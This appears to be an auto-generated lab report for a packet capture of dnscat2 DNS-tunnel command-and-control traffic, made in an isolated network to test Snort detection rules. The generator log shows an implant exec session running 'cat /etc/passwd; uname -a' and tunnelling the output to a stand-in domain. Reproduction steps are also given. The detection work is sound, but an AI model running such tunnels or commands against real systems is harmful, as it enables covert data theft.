# attack.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:49:53Z; regenerate with: cyberlab doc <lab> attack.pcap -->

Domain mode: hex-encoded queries <hex>.updates.example.net; rule 1091206 (hex label burst) fires.

| | |
|---|---|
| Mission | dnscat2 DNS tunnel C2 in domain and direct modes (attack) vs ordinary DNS lookups (benign), for Snort 3 rules |
| Standards | [T1071.004](https://attack.mitre.org/techniques/T1071/004/) |
| Lab | `1091205.sg2_dnscat2` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:49:52Z |
| Frames | 42 (ether, pcap) |
| Duration | 20.104522 seconds (first packet 2026-12-05 20:49:25.961626 UTC) |
| Size | 10272 bytes |
| SHA-256 | `8d928a20697616257545f52d684595c20ca0adf18b35681ea892f435dcfa732f` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.28.0.2`** (lab service `generator`, `snortg2/kali-tools:20261205`) attacks **Victim `172.28.0.1`** (lab service `victim`, `snortg2/kali-tools:20261205`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.28.0.2<br/>service generator<br/>snortg2/kali-tools:20261205"]
    n1["Victim<br/>172.28.0.1<br/>service victim<br/>snortg2/kali-tools:20261205"]
  end
  n0 -- "21 frames" --> n1
  n1 -- "21 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.28.0.2` | `72:17:38:1d:aa:84` | `generator` (`snortg2/kali-tools:20261205`) | 21 | 21 | Docker, while the lab ran |
| Victim | `172.28.0.1` | `d6:a9:c1:60:29:ce` | `victim` (`snortg2/kali-tools:20261205`) | 21 | 21 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1071.004](https://attack.mitre.org/techniques/T1071/004/) | Application Layer Protocol: DNS (attack.mitre.org/techniques/T1071/004/, fetched 2026-12-05) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** ATT&CK T1071.004 + dnscat2 README (github.com/iagox86/dnscat2: domain mode vs direct "dnscat." mode) → dnscat2 0.07 client --exec session to the Kali dnscat2 server

## What it contains

- **Protocol:** DNS over UDP 53
- **Made for:** snort-rule-generator (unattended, issue #91 batch 2 writer snort-G2): test_rule.sh --attack/--benign, snort.sh probe
- **Mission scope:** DNS tunnelling C2 with dnscat2 (T1071.004); dnscat2 0.07 server and C client
- **Requested:** 2026-12-05: snort-G2 batch-2 writer request → attack.pcap, attack-direct.pcap, benign.pcap

### Exchange

30 of 42 frames, in order, from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.28.0.2
  participant p1 as Victim<br/>172.28.0.1
  p0->>p1: [1] 0.000 s DNS Standard query 0x7037 CNAME d11003668f000000003b6cbaa…
  p1-->>p0: [2] 0.001 s DNS Standard query response 0x7037 No such name CNAME d11…
  p0->>p1: [3] 1.005 s DNS Standard query 0xc681 CNAME 472803668f000000003b6cbaa…
  p1-->>p0: [4] 1.005 s DNS Standard query response 0xc681 No such name CNAME 472…
  p0->>p1: [5] 2.007 s DNS Standard query 0x8008 MX 9c1d03668f000000003b6cbaa99f…
  p1-->>p0: [6] 2.008 s DNS Standard query response 0x8008 No such name MX 9c1d03…
  p0->>p1: [7] 3.011 s DNS Standard query 0xe22e TXT cc5303668f000000003b6cbaa99…
  p1-->>p0: [8] 3.012 s DNS Standard query response 0xe22e No such name TXT cc530…
  p0->>p1: [9] 4.013 s DNS Standard query 0x2f3a MX 247103668f000000003b6cbaa99f…
  p1-->>p0: [10] 4.014 s DNS Standard query response 0x2f3a No such name MX 24710…
  p0->>p1: [11] 5.016 s DNS Standard query 0x03e1 TXT 2b3f03668f000000003b6cbaa9…
  p1-->>p0: [12] 5.016 s DNS Standard query response 0x03e1 No such name TXT 2b3f…
  p0->>p1: [13] 6.019 s DNS Standard query 0xc5d2 MX 3c0503668f000000003b6cbaa99…
  p1-->>p0: [14] 6.020 s DNS Standard query response 0xc5d2 No such name MX 3c050…
  p0->>p1: [15] 7.023 s DNS Standard query 0x563e TXT 15fe03668f000000003b6cbaa9…
  p1-->>p0: [16] 7.023 s DNS Standard query response 0x563e No such name TXT 15fe…
  p0->>p1: [17] 8.026 s DNS Standard query 0xd8b3 CNAME 881a03668f000000003b6cba…
  p1-->>p0: [18] 8.026 s DNS Standard query response 0xd8b3 No such name CNAME 88…
  p0->>p1: [19] 9.028 s DNS Standard query 0xd5fd CNAME 5c5e03668f000000003b6cba…
  p1-->>p0: [20] 9.029 s DNS Standard query response 0xd5fd No such name CNAME 5c…
  p0->>p1: [21] 10.031 s DNS Standard query 0x63bd TXT 60e703668f000000003b6cbaa…
  p1-->>p0: [22] 10.031 s DNS Standard query response 0x63bd No such name TXT 60e…
  p0->>p1: [23] 11.034 s DNS Standard query 0xa2bd TXT 7f6003668f000000003b6cbaa…
  p1-->>p0: [24] 11.034 s DNS Standard query response 0xa2bd No such name TXT 7f6…
  p0->>p1: [25] 12.037 s DNS Standard query 0xfe94 CNAME ecbe03668f000000003b6cb…
  p1-->>p0: [26] 12.037 s DNS Standard query response 0xfe94 No such name CNAME e…
  p0->>p1: [27] 13.039 s DNS Standard query 0x5b08 MX 04bb03668f000000003b6cbaa9…
  p1-->>p0: [28] 13.039 s DNS Standard query response 0x5b08 No such name MX 04bb…
  p0->>p1: [29] 14.041 s DNS Standard query 0x2931 TXT 03db03668f000000003b6cbaa…
  p1-->>p0: [30] 14.042 s DNS Standard query response 0x2931 No such name TXT 03d…
  Note over p0,p1: 12 more frame(s) not drawn
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 1 s, all directions"
  x-axis "seconds since the first frame" ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "11", "12", "13", "14", "15", "16", "17", "18", "19", "20"]
  y-axis "frames"
  bar [2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "DNS" : 42
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:42 bytes:9576
  ip                                     frames:42 bytes:9576
    udp                                  frames:42 bytes:9576
      dns                                frames:42 bytes:9576
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.28.0.2           <-> 172.28.0.1                21 4788 bytes      21 4788 bytes      42 9576 bytes     0.000000000        20.1045
```

Packets (first 40 of 42) (`tshark -n -r attack.pcap`):

```text
    1   0.000000   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x7037 CNAME d11003668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9 …
    2   0.000570   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x7037 No such name CNAME d11003668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778 …
    3   1.004788   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0xc681 CNAME 472803668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9 …
    4   1.005197   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0xc681 No such name CNAME 472803668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778 …
    5   2.007307   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x8008 MX 9c1d03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9. …
    6   2.008265   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x8008 No such name MX 9c1d03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778235 …
    7   3.010988   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0xe22e TXT cc5303668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9 …
    8   3.011539   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0xe22e No such name TXT cc5303668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c77823 …
    9   4.013395   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x2f3a MX 247103668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9. …
   10   4.013843   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x2f3a No such name MX 247103668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778235 …
   11   5.016097   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x03e1 TXT 2b3f03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9 …
   12   5.016497   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x03e1 No such name TXT 2b3f03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c77823 …
   13   6.019248   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0xc5d2 MX 3c0503668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9. …
   14   6.019788   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0xc5d2 No such name MX 3c0503668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778235 …
   15   7.022696   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x563e TXT 15fe03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9 …
   16   7.023110   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x563e No such name TXT 15fe03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c77823 …
   17   8.025793   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0xd8b3 CNAME 881a03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9 …
   18   8.026428   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0xd8b3 No such name CNAME 881a03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778 …
   19   9.028097   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0xd5fd CNAME 5c5e03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9 …
   20   9.028712   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0xd5fd No such name CNAME 5c5e03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778 …
   21  10.030675   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x63bd TXT 60e703668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9 …
   22  10.031124   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x63bd No such name TXT 60e703668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c77823 …
   23  11.033609   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0xa2bd TXT 7f6003668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9 …
   24  11.034116   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0xa2bd No such name TXT 7f6003668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c77823 …
   25  12.036759   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0xfe94 CNAME ecbe03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9 …
   26  12.037176   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0xfe94 No such name CNAME ecbe03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778 …
   27  13.038889   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x5b08 MX 04bb03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9. …
   28  13.039297   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x5b08 No such name MX 04bb03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778235 …
   29  14.041445   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x2931 TXT 03db03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9 …
   30  14.041886   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x2931 No such name TXT 03db03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c77823 …
   31  15.044040   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x1840 TXT 1fa103668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9 …
   32  15.044405   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x1840 No such name TXT 1fa103668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c77823 …
   33  16.046264   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x4b62 CNAME 94cf03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9 …
   34  16.046709   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x4b62 No such name CNAME 94cf03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778 …
   35  17.048432   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x6085 CNAME caae03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9 …
   36  17.050461   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x6085 No such name CNAME caae03668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778 …
   37  18.052325   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0xdc8a MX 8dc003668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9. …
   38  18.052734   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0xdc8a No such name MX 8dc003668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c778235 …
   39  19.054641   172.28.0.2 → 172.28.0.1   DNS 228 Standard query 0x0e99 TXT 4f7503668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c7782357746b8242387380b8f9b9 …
   40  19.055259   172.28.0.1 → 172.28.0.2   DNS 228 Standard query response 0x0e99 No such name TXT 4f7503668f000000003b6cbaa99f52f47e6637c9a32669f6b8fe411b407b.b28df8b78f0e5356d4231a256961c7f4c77823 …
… 2 more
```

</details>

## Mechanism: dnscat2 DNS tunnel (T1071.004)

**Who is who:** `generator` = dnscat2 C client 0.07 (the implant), `victim` = dnscat2 Ruby server 0.07 on UDP 53 (attack modes) or dnsmasq (benign). Addresses: see each `out/<trace>.md`.

```mermaid
sequenceDiagram
  participant C as dnscat client
  participant S as dnscat2 server :53
  C->>S: query TXT/CNAME/MX <hex(dnscat packet)>.updates.example.net (or dnscat.<hex>)
  S-->>C: answer carrying <hex(dnscat packet)> in TXT/CNAME/MX data
  loop session (SYN, MSG polls/data, FIN)
    C->>S: next hex-encoded packet
    S-->>C: hex-encoded reply
  end
```

dnscat2 encodes each tunnel packet (packet id, type, session id, sequence numbers, data) as lowercase hex and splits it into DNS labels. In domain mode the labels sit under the attacker's domain; without a domain the client prefixes "dnscat." so the server recognises its traffic.

### In this trace

```mermaid
sequenceDiagram
  participant C as dnscat --dns domain=updates.example.net
  participant S as dnscat2-server
  C->>S: <hex>.updates.example.net (exec session output)
  S-->>C: hex replies
```

### References

- [MITRE ATT&CK T1071.004](https://attack.mitre.org/techniques/T1071/004/)
- [dnscat2 README and protocol docs](https://github.com/iagox86/dnscat2)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "dns.flags.response == 0 && dns.qry.name contains \"updates.example.net\"", "min": 20, "claim": "tunnel queries under the dnscat2 domain"},
  {"filter": "dns.qry.type == 16 || dns.qry.type == 5 || dns.qry.type == 15", "min": 20, "claim": "TXT/CNAME/MX query types (dnscat2 default types)"},
  {"filter": "dns", "min": 40, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 42 frames (1..50000)
- PASS 'dns.flags.response == 0 && dns.qry.name contains "updates.example.net"' matches 21 frame(s), expected 20..∞ [claim: tunnel queries under the dnscat2 domain]
- PASS 'dns.qry.type == 16 || dns.qry.type == 5 || dns.qry.type == 15' matches 42 frame(s), expected 20..∞ [claim: TXT/CNAME/MX query types (dnscat2 default types)]
- PASS 'dns' matches 42 frame(s), expected 40..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 5 checks, PASS"]
  s6["out/attack.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — the real tool runs in a lab container (real stack timing and framing)
- **Server/client:** snortg2/kali-tools:20261205 (Kali rolling @sha256:84f3e265…, packages pinned in ../../img/Dockerfile) for victim and generator
- **Command:** `cyberlab run <lab> attack`
- **Environment:** `MODE=attack`, `PCAP=attack`, `CYBERLAB_TIMEOUT=300`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack.pcap udp port 53 or icmp` (network of `service:victim`) |
| generator | `snortg2/kali-tools:20261205` | `bash /lab/gen.sh victim attack` |
| victim | `snortg2/kali-tools:20261205` | `bash /lab/victim.sh attack` |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `snortg2/kali-tools:20261205` | `sha256:1b3a473103e2` | — | linux/arm64 |
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `cf034a620cba1736…` | same |
| [`gen.sh`](../gen.sh) | `5022ad9747ad565c…` | same |
| [`victim.sh`](../victim.sh) | `422b2a1ff20fda13…` | same |

Generator output (last 15 lines of [`attack.generator.log`](attack.generator.log)):

```text
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: The server hasn't returned a valid response in the last 20 attempts.. closing session.
[[ WARNING ]] :: exec driver shut down; killing process 14
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
Creating DNS driver:
 domain = updates.example.net
 host   = 0.0.0.0
 port   = 53
 type   = TXT,CNAME,MX
 server = 172.28.0.1
Creating a exec('sh -c 'cat /etc/passwd; uname -a; sleep 20'') session!
[[ FATAL ]] :: There are no active sessions left! Goodbye!
[[ WARNING ]] :: Terminating
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`1091205.sg2_dnscat2`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack` with the copy as `<lab-dir>`. It regenerates `out/attack.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
